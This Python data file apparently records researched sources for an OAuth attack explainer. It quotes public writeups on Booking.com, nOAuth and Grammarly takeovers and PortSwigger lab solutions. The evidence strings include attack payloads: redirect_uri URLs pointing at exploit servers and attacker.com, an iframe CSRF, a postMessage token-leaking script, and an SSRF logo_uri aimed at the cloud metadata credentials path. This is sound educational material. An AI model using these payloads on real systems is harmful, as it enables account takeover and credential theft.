"""Researched sources for the OAuth stage plan.

Every entry is a real page fetched during the research pass; `evidence` holds
verbatim (or near-verbatim) passages that the facsimiles quote. The validator
accepts a stage string when it is a phrase from the script's VISUAL line OR
from one of these records, so this file is the provenance ledger for anything
that is not a hand-authored shot direction.
"""

S_BOOK = {
    "id": "salt-booking",
    "publisher": "Salt Labs",
    "title": "Traveling with OAuth — Account Takeover on Booking.com",
    "author": "Aviad Carmel",
    "date": "2023-03-02",
    "url": "https://salt.security/blog/traveling-with-oauth-account-takeover-on-booking-com",
    "evidence": [
        "Traveling with OAuth — Account Takeover on Booking.com",
        "March 2, 2023", "2 March 2023",
        "Aviad Carmel, Security Researcher, Salt Labs",
        "I was able to chain together three different security issues, which I will explain in detail, to enable full account takeover at Booking.com.",
        "Security gap 1 — not allowing a unique path",
        "Security gap 2 — open redirection",
        "https://www.facebook.com/v3.0/dialog/oauth?redirect_uri=https://account.booking.com/&scope=email&client_id=210068525731476&state=large_object]&response_type=code",
        "https://account.booking.com/oauth2/authorize?aid=123;client_id=d1cDdLj40ACItEtxJLTo;redirect_uri=https://account.booking.com/settings/oauth_callback;response_type=code;state=eyJteX...ifQ",
        "By changing the response type from code to code, token. Facebook will send both the code and the token in the hash fragment.",
        "Booking redirects the victim to: https://attacker.com/index.php",
        "attackers could then use the compromised booking.com login to also log into sister company Kayak.com",
    ],
}

S_DESCOPE = {
    "id": "descope-noauth",
    "publisher": "Descope",
    "title": "nOAuth: How Microsoft OAuth Misconfiguration Can Lead to Full Account Takeover",
    "author": "Omer Cohen",
    "date": "2023-06-20",
    "url": "https://www.descope.com/blog/post/noauth",
    "evidence": [
        "nOAuth: How Microsoft OAuth Misconfiguration Can Lead to Full Account Takeover",
        "Company Updates", "June 20, 2023", "20 June 2023",
        "Omer Cohen, Chief Security Officer",
        "According to the OAuth specification, the user is uniquely identified by the sub (subject) claim.",
        "In Microsoft Azure AD, the email claim is both mutable and unverified so it should never be trusted or used as an identifier.",
        "A bad actor can change the Email attribute under Contact Information in the Azure AD account to control the email claim in the returned identity JWT.",
        "Victim's email address: omer@descope[.]com",
        "Attacker's email address: badguy@l33th4x0r.onmicrosoft.com",
        "in the case of nOAuth, as the email address is not trusted or verified, merging user accounts results in full account takeover by the attacker",
        "nOAuth is an authentication implementation flaw that can affect Microsoft Azure AD multi-tenant OAuth applications.",
    ],
}

S_MSRC = {
    "id": "msrc-nosauth",
    "publisher": "Microsoft Security Response Center",
    "title": "Potential Risk of Privilege Escalation in Azure AD Applications",
    "author": "MSRC",
    "date": "2023-06-20",
    "url": "https://www.microsoft.com/en-us/msrc/blog/2023/06/potential-risk-of-privilege-escalation-in-azure-ad-applications",
    "evidence": [
        "Potential Risk of Privilege Escalation in Azure AD Applications",
        "June 20, 2023",
        "Microsoft recommends never using the email claim for authorization purposes.",
        "An attacker can falsify the email claim in tokens issued to applications.",
        "use of the email claim from access tokens for authorization can lead to an escalation of privilege",
    ],
}

S_SALT_GRAM = {
    "id": "salt-ohauth",
    "publisher": "Salt Labs",
    "title": "Oh-Auth — Abusing OAuth to take over millions of accounts",
    "author": "Aviad Carmel",
    "date": "2023-10-24",
    "url": "https://salt.security/blog/oh-auth-abusing-oauth-to-take-over-millions-of-accounts",
    "evidence": [
        "Oh-Auth — Abusing OAuth to take over millions of accounts",
        "October 24, 2023", "24 October 2023",
        "Hackers could take over millions of accounts on Grammarly, Vidio and Bukalapak.",
        "The outcome of this research impacted hundreds of millions of users",
        "Vidio is an online video streaming platform with 100M monthly active users.",
        "In the case of Vidio, the App ID is 92356.",
        "it is the responsibility of the developer to verify the access token",
        "Instead of calling the token secret123 I called it token_of_Dan_for_Vidio.com(92356)",
    ],
}

S_LAB_IMPLICIT = {
    "id": "ps-implicit",
    "publisher": "PortSwigger Web Security Academy",
    "title": "Lab: Authentication bypass via OAuth implicit flow",
    "author": "PortSwigger",
    "date": "",
    "url": "https://portswigger.net/web-security/oauth/lab-oauth-authentication-bypass-via-oauth-implicit-flow",
    "evidence": [
        "Lab: Authentication bypass via OAuth implicit flow",
        "APPRENTICE",
        "This lab uses an OAuth service to allow users to log in with their social media account. Flawed validation by the client application makes it possible for an attacker to log in to other users' accounts without knowing their password.",
        "You can log in with your own social media account using the following credentials: wiener:peter",
        "This starts from the authorization request GET /auth?client_id=[...]",
        "It then logs the user in by sending a POST request containing this information to its own /authenticate endpoint, along with the access token.",
        "In Repeater, change the email address to carlos@carlos-montoya.net and send the request.",
        "Right-click on the POST request and select Request in browser In original session",
        "ACCESS THE LAB",
    ],
}

S_LAB_REDIRECT = {
    "id": "ps-redirect-uri",
    "publisher": "PortSwigger Web Security Academy",
    "title": "Lab: OAuth account hijacking via redirect_uri",
    "author": "PortSwigger",
    "date": "",
    "url": "https://portswigger.net/web-security/oauth/lab-oauth-account-hijacking-via-redirect-uri",
    "evidence": [
        "Lab: OAuth account hijacking via redirect_uri",
        "PRACTITIONER",
        "A misconfiguration by the OAuth provider makes it possible for an attacker to steal authorization codes associated with other users' accounts.",
        "you can submit any arbitrary value as the redirect_uri without encountering an error",
        "Change the redirect_uri to point to the exploit server, then send the request and follow the redirect.",
        '<iframe src="https://oauth-YOUR-LAB-OAUTH-SERVER-ID.oauth-server.net/auth?client_id=YOUR-LAB-CLIENT-ID&redirect_uri=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net&response_type=code&scope=openid%20profile%20email"></iframe>',
        "https://YOUR-LAB-ID.web-security-academy.net/oauth-callback?code=STOLEN-CODE",
        "delete carlos to solve the lab",
    ],
}

S_LAB_OPENREDIR = {
    "id": "ps-open-redirect",
    "publisher": "PortSwigger Web Security Academy",
    "title": "Lab: Stealing OAuth access tokens via an open redirect",
    "author": "PortSwigger",
    "date": "",
    "url": "https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-an-open-redirect",
    "evidence": [
        "Lab: Stealing OAuth access tokens via an open redirect",
        "OAUTH AUTHENTICATION",
        "Flawed validation by the OAuth service makes it possible for an attacker to leak access tokens to arbitrary pages on the client application.",
        "you can append additional characters to the default value without encountering an error, including the /../ path traversal sequence",
        "https://YOUR-LAB-ID.web-security-academy.net/oauth-callback/../post?postId=1",
        "https://oauth-YOUR-OAUTH-SERVER-ID.oauth-server.net/auth?client_id=YOUR-LAB-CLIENT-ID&redirect_uri=https://YOUR-LAB-ID.web-security-academy.net/oauth-callback/../post/next?path=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/exploit&response_type=token&nonce=399721827&scope=openid%20profile%20email",
        "Notice that this is an open redirect. You can even supply an absolute URL to elicit a redirect to a completely different domain",
        "<script> window.location = '/?'+document.location.hash.substr(1) </script>",
        "your access token is included in the URL as a fragment",
    ],
}

S_LAB_PROXY = {
    "id": "ps-proxy-page",
    "publisher": "PortSwigger Web Security Academy",
    "title": "Lab: Stealing OAuth access tokens via a proxy page",
    "author": "PortSwigger",
    "date": "",
    "url": "https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-a-proxy-page",
    "evidence": [
        "Lab: Stealing OAuth access tokens via a proxy page",
        "EXPERT",
        "identify a secondary vulnerability in the client application and use this as a proxy to steal an access token for the admin user's account",
        "the /post/comment/comment-form page uses the postMessage() method to send the window.location.href property to its parent window",
        "it allows messages to be posted to any origin (*)",
        "<script> window.addEventListener('message', function(e) { fetch(\"/\" + encodeURIComponent(e.data.data)) }, false) </script>",
        "redirect_uri=https://YOUR-LAB-ID.web-security-academy.net/oauth-callback/../post/comment/comment-form&response_type=token&nonce=-1552239120&scope=openid%20profile%20email",
        "the path is the full URL of the comment form, along with a fragment containing the access token",
    ],
}

S_LAB_LINK = {
    "id": "ps-forced-linking",
    "publisher": "PortSwigger Web Security Academy",
    "title": "Lab: Forced OAuth profile linking",
    "author": "PortSwigger",
    "date": "",
    "url": "https://portswigger.net/web-security/oauth/lab-oauth-forced-oauth-profile-linking",
    "evidence": [
        "Lab: Forced OAuth profile linking",
        "PRACTITIONER",
        "use a CSRF attack to attach your own social media profile to the admin user's account on the blog website",
        "This lab gives you the option to attach a social media profile to your account so that you can log in via OAuth instead of using the normal username and password.",
        "the redirect_uri for this functionality sends the authorization code to /oauth-linking",
        "notice that the request does not include a state parameter to protect against CSRF attacks",
        "Go to Burp Proxy and forward any requests until you have intercepted the one for GET /oauth-linking?code=[...]",
        "Drop the request. This is important to ensure that the code is not used and, therefore, remains valid.",
        "create an iframe in which the src attribute points to the URL you just copied",
        "it will complete the OAuth flow using your social media profile, attaching it to the admin account on the blog website",
    ],
}

S_LAB_SSRF = {
    "id": "ps-registration-ssrf",
    "publisher": "PortSwigger Web Security Academy",
    "title": "Lab: SSRF via OpenID dynamic client registration",
    "author": "PortSwigger",
    "date": "",
    "url": "https://portswigger.net/web-security/oauth/openid/lab-oauth-ssrf-via-openid-dynamic-client-registration",
    "evidence": [
        "Lab: SSRF via OpenID dynamic client registration",
        "OAUTH AUTHENTICATION",
        "Some client-specific data is used in an unsafe way by the OAuth service, which exposes a potential vector for SSRF.",
        "Notice that the client registration endpoint is located at /reg",
        "POST /reg HTTP/1.1",
        "Content-Type: application/json",
        '"redirect_uris" : [ "https://example.com" ]',
        "the Authorize page displays the client application's logo. This is fetched from /client/CLIENT-ID/logo",
        "client applications can provide the URL for their logo using the logo_uri property during dynamic registration",
        '"logo_uri" : "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin/"',
        "the response contains the sensitive metadata for the OAuth provider's cloud environment, including the secret access key",
        "Observe that the response contains various metadata associated with your new client application, including a new client_id",
    ],
}
